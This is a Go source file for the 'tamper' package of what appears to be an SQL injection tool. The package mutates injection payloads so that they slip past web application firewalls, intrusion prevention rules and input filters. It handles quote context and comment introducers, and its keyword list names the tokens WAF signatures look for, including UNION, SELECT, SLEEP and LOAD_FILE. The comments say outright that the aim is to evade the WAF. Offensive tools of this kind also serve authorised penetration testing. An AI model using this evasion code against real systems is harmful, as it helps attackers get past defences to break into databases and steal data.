// Package tamper implements payload mutation ("tamper scripts") used to evade
// WAFs, IPS rules and naive input filters. Each Fn takes a rendered SQL payload
// and returns a mutated equivalent. Tampers are applied in the order given by
// the user (or by waf.SuggestTampers) immediately before URL encoding.
package tamper

import (
	"fmt"
	"math/rand"
	"sort"
	"strings"
)

// Fn mutates a payload string.
type Fn func(string) string

// Entry is a registered tamper with metadata used by --list-tampers.
type Entry struct {
	Name string
	DBMS string // "" = generic
	Desc string
	Fn   Fn
}

var registry = map[string]Entry{}

func register(name, dbms, desc string, fn Fn) {
	registry[name] = Entry{Name: name, DBMS: dbms, Desc: desc, Fn: fn}
}

// Get returns a single tamper by name.
func Get(name string) (Entry, bool) {
	e, ok := registry[strings.ToLower(strings.TrimSpace(name))]
	return e, ok
}

// List returns all tampers sorted by name.
func List() []Entry {
	out := make([]Entry, 0, len(registry))
	for _, e := range registry {
		out = append(out, e)
	}
	sort.Slice(out, func(i, j int) bool { return out[i].Name < out[j].Name })
	return out
}

// Chain is an ordered set of tampers resolved from a comma-separated spec.
type Chain struct {
	entries []Entry
}

// Parse resolves "space2comment,randomcase" into a Chain.
func Parse(spec string) (*Chain, error) {
	c := &Chain{}
	if strings.TrimSpace(spec) == "" {
		return c, nil
	}
	for _, name := range strings.Split(spec, ",") {
		name = strings.ToLower(strings.TrimSpace(name))
		if name == "" {
			continue
		}
		e, ok := registry[name]
		if !ok {
			return nil, fmt.Errorf("unknown tamper %q (see --list-tampers)", name)
		}
		c.entries = append(c.entries, e)
	}
	return c, nil
}

// Names returns the resolved tamper names in application order.
func (c *Chain) Names() []string {
	if c == nil {
		return nil
	}
	out := make([]string, 0, len(c.entries))
	for _, e := range c.entries {
		out = append(out, e.Name)
	}
	return out
}

// Empty reports whether the chain will mutate anything.
func (c *Chain) Empty() bool { return c == nil || len(c.entries) == 0 }

// Apply runs every tamper in order.
func (c *Chain) Apply(payload string) string {
	if c == nil || payload == "" {
		return payload
	}
	for _, e := range c.entries {
		payload = e.Fn(payload)
	}
	return payload
}

// ---------------------------------------------------------------------------
// helpers
// ---------------------------------------------------------------------------

// initialQuoteState reports the string-literal context a payload *starts* in.
//
// A payload is spliced into a value the application already quoted, so one that
// carries a breakout quote begins inside that literal and its first quote
// leaves it. Starting from "not in a string" inverts every region: the SQL
// after the breakout is mistaken for string data, every tamper skips it, and
// the untouched payload walks into the WAF it was meant to evade.
func initialQuoteState(s string) (inSingle, inDouble bool) {
	// Only a payload that *opens* with a quote is breaking out of the
	// application's literal. A quote appearing later (" AND name='john doe'")
	// opens a literal of the payload's own and must still be protected.
	t := strings.TrimLeft(s, " \t")
	if strings.HasPrefix(t, "'") {
		return true, false
	}
	if strings.HasPrefix(t, `"`) {
		return false, true
	}
	return false, false
}

// quoteAware walks s and calls fn for every byte index that is NOT inside a
// single/double quoted SQL string literal and NOT part of a %XX escape.
// fn returns the replacement for that byte; returning "" keeps the original.
func quoteAware(s string, fn func(i int, b byte) string) string {
	var sb strings.Builder
	inSingle, inDouble := initialQuoteState(s)
	for i := 0; i < len(s); i++ {
		b := s[i]
		switch {
		case b == '\'' && !inDouble:
			inSingle = !inSingle
			sb.WriteByte(b)
			continue
		case b == '"' && !inSingle:
			inDouble = !inDouble
			sb.WriteByte(b)
			continue
		}
		if inSingle || inDouble {
			sb.WriteByte(b)
			continue
		}
		// preserve existing percent-encoding
		if b == '%' && i+2 < len(s) && isHex(s[i+1]) && isHex(s[i+2]) {
			sb.WriteString(s[i : i+3])
			i += 2
			continue
		}
		if r := fn(i, b); r != "" {
			sb.WriteString(r)
		} else {
			sb.WriteByte(b)
		}
	}
	return sb.String()
}

func isHex(b byte) bool {
	return (b >= '0' && b <= '9') || (b >= 'a' && b <= 'f') || (b >= 'A' && b <= 'F')
}

// replaceSpaces swaps every space outside a quoted literal for repl.
// repl is a function so callers can randomise per occurrence.
func replaceSpaces(s string, repl func() string) string {
	// Stop at a "--" comment introducer. MySQL only treats "--" as a comment
	// when real whitespace follows it, so rewriting that space to /**/ revives
	// the commented-out tail as SQL ("--/**/wXyW" parses wXyW as a column and
	// the query dies). Everything past it is comment text, so there is nothing
	// to disguise anyway.
	cut := len(s)
	if i := strings.Index(s, "--"); i >= 0 {
		cut = i
	}
	return quoteAware(s, func(i int, b byte) string {
		if b == ' ' && i < cut {
			return repl()
		}
		return ""
	})
}

// keywords covers the tokens WAF signatures usually key on.
var keywords = []string{
	"UNION", "SELECT", "INSERT", "UPDATE", "DELETE", "DROP", "FROM", "WHERE",
	"AND", "OR", "ORDER", "GROUP", "HAVING", "LIMIT", "OFFSET", "JOIN", "CASE",
	"WHEN", "THEN", "ELSE", "END", "LIKE", "NULL", "TRUE", "FALSE", "BETWEEN",
	"EXISTS", "CONCAT", "CONCAT_WS", "GROUP_CONCAT", "SUBSTRING", "SUBSTR",
	"MID", "ASCII", "ORD", "CHAR", "HEX", "UNHEX", "SLEEP", "BENCHMARK",
	"IF", "IFNULL", "NULLIF", "CAST", "CONVERT", "DATABASE", "SCHEMA", "USER",
	"VERSION", "TABLE_NAME", "COLUMN_NAME", "INFORMATION_SCHEMA", "LOAD_FILE",
	"EXTRACTVALUE", "UPDATEXML", "WAITFOR", "DELAY", "PG_SLEEP", "DBMS_PIPE",
}

// applyToKeywords rewrites each occurrence of a keyword (case-insensitive,
// word-boundary aligned, outside quotes) using fn.
func applyToKeywords(s string, fn func(kw string) string) string {
	return applyToKeywordCalls(s, func(kw string, _ bool) (string, bool) {
		return fn(kw), false
	})
}

// applyToKeywordCalls is applyToKeywords for rewrites that must know whether a
// keyword is a function call -- a keyword directly followed by "(". MySQL only
// resolves a builtin when nothing separates the name from its parenthesis, so a
// rewrite that inserts anything between them (a version comment, whitespace)
// turns MID(...) into a call to the user-defined function `db`.`MID` and the
// query dies with ERROR 1630. Such a rewrite returns consumedParen=true and
// takes the "(" into its own output.
func applyToKeywordCalls(s string, fn func(kw string, isCall bool) (string, bool)) string {
	upper := strings.ToUpper(s)
	type hit struct{ start, end int }
	var hits []hit
	for _, kw := range keywords {
		off := 0
		for {
			idx := strings.Index(upper[off:], kw)
			if idx < 0 {
				break
			}
			start := off + idx
			end := start + len(kw)
			off = end
			if start > 0 && isWordByte(s[start-1]) {
				continue
			}
			if end < len(s) && isWordByte(s[end]) {
				continue
			}
			if insideQuotes(s, start) {
				continue
			}
			hits = append(hits, hit{start, end})
		}
	}
	if len(hits) == 0 {
		return s
	}
	sort.Slice(hits, func(i, j int) bool { return hits[i].start < hits[j].start })
	var sb strings.Builder
	last := 0
	for _, h := range hits {
		if h.start < last { // overlapping match (e.g. SUBSTR inside SUBSTRING)
			continue
		}
		isCall := h.end < len(s) && s[h.end] == '('
		sb.WriteString(s[last:h.start])
		repl, consumedParen := fn(s[h.start:h.end], isCall)
		sb.WriteString(repl)
		last = h.end
		if consumedParen {
			last++ // the "(" was folded into the replacement
		}
	}
	sb.WriteString(s[last:])
	return sb.String()
}

func isWordByte(b byte) bool {
	return b == '_' || (b >= '0' && b <= '9') || (b >= 'a' && b <= 'z') || (b >= 'A' && b <= 'Z')
}

// insideQuotes reports whether pos falls inside a SQL string literal.
//
// A payload is spliced into a value the application already quoted, so when it
// carries a breakout quote it *starts* inside that literal and the first quote
// leaves it. Assuming the opposite inverts every region: the SQL after the
// breakout looks like string data, tampering skips it, and the untouched
// payload walks straight into the WAF it was supposed to evade.
func insideQuotes(s string, pos int) bool {
	inSingle, inDouble := initialQuoteState(s)
	for i := 0; i < pos && i < len(s); i++ {
		switch s[i] {
		case '\'':
			if !inDouble {
				inSingle = !inSingle
			}
		case '"':
			if !inSingle {
				inDouble = !inDouble
			}
		}
	}
	return inSingle || inDouble
}

func randStr(n int) string {
	const alphabet = "abcdefghijklmnopqrstuvwxyz"
	b := make([]byte, n)
	for i := range b {
		b[i] = alphabet[rand.Intn(len(alphabet))]
	}
	return string(b)
}

func pick(opts ...string) string { return opts[rand.Intn(len(opts))] }
